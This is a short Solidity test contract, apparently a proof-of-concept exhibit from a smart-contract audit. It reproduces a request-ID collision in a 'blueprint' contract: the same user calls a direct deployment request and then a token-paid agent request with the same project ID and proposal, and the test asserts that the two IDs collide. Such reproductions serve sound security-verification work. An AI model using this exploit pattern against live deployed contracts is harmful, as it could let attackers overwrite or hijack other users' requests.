// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xB0B);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory proposal = "base64Proposal";
        string memory url1 = "https://server1";
        string memory url2 = "https://server2";

        // First: direct deployment request (index 0)
        vm.prank(user);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url1);

        // Second: token-paid agent request, same projectId/proposal, different serverURL
        vm.prank(user);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                projectId, proposal, address(0), url2, address(mockToken)
            )
        );

        // Hypothesis: second call should succeed and collide on index 0
        assertTrue(ok, "second call reverted - no collision");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req2, req1, "requestIDs did not collide");
    }
}
